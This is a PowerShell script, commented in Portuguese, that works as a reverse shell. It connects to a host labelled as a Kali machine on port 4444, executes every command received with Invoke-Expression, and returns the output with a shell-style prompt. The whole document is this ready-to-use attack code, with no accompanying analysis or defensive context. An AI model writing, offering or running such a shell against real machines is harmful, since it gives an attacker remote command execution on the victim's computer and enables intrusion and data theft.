$KaliIP = "192.168.1.10" # Substitua pelo IP real do destino
$Porta  = 4444

$client = $null
$stream = $null

try {
    $client = New-Object System.Net.Sockets.TcpClient($KaliIP, $Porta)
    # Sem ReceiveTimeout curto para não derrubar a leitura em pausas longas
    $stream = $client.GetStream()

    [byte[]]$bytes = 0..65535 | %{ 0 }
    while (($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0) {
        $data = [System.Text.Encoding]::ASCII.GetString($bytes, 0, $i)
        if ([string]::IsNullOrWhiteSpace($data)) { continue }

        $sendback = (iex $data 2>&1 | Out-String)
        $sendback += "PS " + (pwd).Path + "> "
        $sendbyte = [System.Text.Encoding]::ASCII.GetBytes($sendback)
        $stream.Write($sendbyte, 0, $sendbyte.Length)
        $stream.Flush()
    }
}
catch {
    Write-Warning "[-] Erro na conexão ou leitura: $_"
}
finally {
    if ($stream) { $stream.Close() }
    if ($client) { $client.Close() }
}